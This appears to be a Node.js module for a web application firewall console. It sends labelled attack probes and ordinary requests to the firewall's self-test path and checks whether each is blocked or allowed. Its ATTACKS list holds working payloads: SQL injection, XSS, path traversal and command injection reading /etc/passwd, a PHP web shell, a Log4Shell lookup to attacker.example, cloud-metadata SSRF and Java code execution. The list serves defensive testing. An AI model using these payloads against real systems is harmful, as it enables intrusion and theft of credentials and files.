'use strict';
// ---------------------------------------------------------------------------
// The self-test of a site: harmless copies of attacks and ordinary requests, sent to the
// engine's data port under /__aerish-selftest/. The engine checks them with the rules of
// the site and answers what it would have done. Nothing reaches the application, nothing
// is counted or recorded. Only requests with a key that this Console made a moment ago
// are treated like that; the key is deleted afterwards.
// ---------------------------------------------------------------------------
const crypto = require('crypto');
const http = require('http');
const { URL } = require('url');
const { addresses, reloadEngines } = require('./engine-client');
const { fail } = require('./fail');
const { publishEngineSettings } = require('./settings');

// Without WAF_DATA_URL: port 8080 of the address the control port answers on.
const DATA = process.env.WAF_DATA_URL ? new URL(process.env.WAF_DATA_URL) : null;
const PREFIX = '/__aerish-selftest';
const KEY_SECONDS = 120;
const BROWSER = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36';
const q = encodeURIComponent;
const form = (text) => ({ method: 'POST', type: 'application/x-www-form-urlencoded', body: text });

const ATTACKS = [
  { id: 'sqli_login', title: 'Database attack on a sign-in form', path: '/login', ...form('user=' + q("admin' OR '1'='1' -- ") + '&password=x') },
  { id: 'sqli_union', title: 'Reading a database table through the address', path: '/products?id=' + q('1 UNION SELECT username,password FROM users--') },
  { id: 'xss_script', title: 'Script in a search field', path: '/search?q=' + q('<script>alert(document.cookie)</script>') },
  { id: 'xss_attribute', title: 'Script hidden in a picture', path: '/comment', ...form('text=' + q('<img src=x onerror=alert(1)>')) },
  { id: 'path_traversal', title: 'Reading files of the server', path: '/download?file=' + q('../../../../etc/passwd') },
  { id: 'command', title: 'System command in a field', path: '/ping?host=' + q('127.0.0.1; cat /etc/passwd') },
  { id: 'php_code', title: 'PHP code in a form', path: '/contact', ...form('message=' + q('<?php system($_GET["cmd"]); ?>')) },
  { id: 'log4shell', title: 'Log4Shell attack', path: '/?x=' + q('${jndi:ldap://attacker.example/a}') },
  { id: 'ssrf', title: 'Reaching the settings of the cloud', path: '/fetch?url=' + q('http://169.254.169.254/latest/meta-data/') },
  { id: 'secret_file', title: 'Looking for a file with passwords', path: '/.env' },
  { id: 'scanner', title: 'Known attack tool', path: '/', agent: 'sqlmap/1.8#stable (https://sqlmap.org)' },
  { id: 'template', title: 'Java attack through a field', path: '/profile?name=' + q('#{T(java.lang.Runtime).getRuntime().exec("id")}') },
];
const NORMAL = [
  { id: 'home', title: 'Opening the home page', path: '/' },
  { id: 'search', title: 'Searching with ordinary words', path: '/search?q=' + q('sepatu lari ukuran 42') },
  { id: 'signin', title: 'Signing in', path: '/login', ...form('user=siti.rahma&password=' + q('Teratai-Biru-2026')) },
  { id: 'name', title: 'A name with an apostrophe', path: '/register', ...form('name=' + q("Ma'ruf O'Brien") + '&city=Yogyakarta') },
  { id: 'json', title: 'Data from an app', path: '/api/orders', method: 'POST', type: 'application/json', body: JSON.stringify({ item: 'Kopi Gayo 250 g', amount: 2, note: 'Tolong dibungkus rapi' }) },
  { id: 'message', title: 'A longer message with several lines', path: '/contact', ...form('message=' + q('Selamat pagi,\nsaya ingin menanyakan harga & waktu kirim.\nTerima kasih!')) },
];

async function dataPort() {
  if (DATA) return { host: DATA.hostname.replace(/^\[|\]$/g, ''), port: Number(DATA.port) || 80 };
  const [host] = await addresses();
  return host ? { host, port: 8080 } : null;
}

// The engine's answer, or null when it did not recognise the request as a self-test.
function send(target, host, key, probe) {
  return new Promise((resolve, reject) => {
    const body = probe.body === undefined ? null : Buffer.from(probe.body);
    const headers = { Host: host, 'User-Agent': probe.agent || BROWSER, Accept: 'text/html,application/json;q=0.9,*/*;q=0.8', 'Accept-Language': 'id,en;q=0.8', 'X-Aerish-Selftest': key, ...(body ? { 'Content-Type': probe.type, 'Content-Length': body.length } : {}) };
    const req = http.request({ ...target, method: probe.method || 'GET', path: PREFIX + probe.path, headers, agent: false }, (res) => {
      let text = '';
      res.setEncoding('utf8');
      res.on('data', (d) => { text += d; if (text.length > 65536) req.destroy(new Error('answer too large')); });
      res.on('end', () => {
        try { const v = JSON.parse(text); if (res.statusCode === 200 && ['allowed', 'blocked', 'detected'].includes(v.action)) return resolve(v); } catch (_) { /* an ordinary answer */ }
        return resolve(null);
      });
      res.on('error', reject);
    });
    const timer = setTimeout(() => req.destroy(new Error('no answer within 5 s')), 5000);
    req.on('close', () => clearTimeout(timer)); req.on('error', reject);
    req.end(body || undefined);
  });
}

// The engine reads the new key within a moment; ask until it knows it.
async function waitForKey(target, host, key) {
  let reached = false;
  for (let i = 0; i < 12; i += 1) {
    try { if (await send(target, host, key, NORMAL[0])) return; reached = true; } catch (_) { /* tried again */ }
    await new Promise((r) => setTimeout(r, 300));
  }
  throw reached
    ? fail(502, 'The WAF did not accept the test. It may be an older version, or the site is not active there yet. Try again in a minute.', null, { code: 'selftest_unsupported' })
    : fail(502, 'The WAF cannot be reached for the test. Check on the page System that it is running.', null, { code: 'engine_down' });
}

// What should happen. A site that is off stops nothing, and the test says so.
const expectedOf = (kind, mode) => (kind === 'normal' ? 'allowed' : mode === 'monitor' ? 'detected' : 'blocked');

async function run(site) {
  const target = await dataPort();
  if (!target) throw fail(502, 'The WAF cannot be reached for the test. Check on the page System that it is running.', null, { code: 'engine_down' });
  const host = String(site.domain).replace(/^\*\./, 'selftest.');
  const key = crypto.randomBytes(24).toString('hex');
  await publishEngineSettings({ selftest: { key, expires_at: Math.floor(Date.now() / 1000) + KEY_SECONDS } });
  const results = [];
  try {
    await reloadEngines();
    await waitForKey(target, host, key);
    for (const [kind, probes] of [['attack', ATTACKS], ['normal', NORMAL]]) {
      for (const probe of probes) {
        const v = await send(target, host, key, probe).catch(() => null);
        const actual = v ? v.action : 'no_answer'; const expected = expectedOf(kind, site.mode);
        results.push({ id: probe.id, title: probe.title, kind, expected, actual, passed: actual === expected, rule_id: v && actual !== 'allowed' ? String(v.rule_id || '') : '' });
      }
    }
  } finally {
    await publishEngineSettings({ selftest: null });
    reloadEngines().catch(() => {});
  }
  return { ran_at: new Date().toISOString(), mode: site.mode, results, passed: results.filter((r) => r.passed).length, total: results.length };
}

module.exports = { ATTACKS, NORMAL, run };
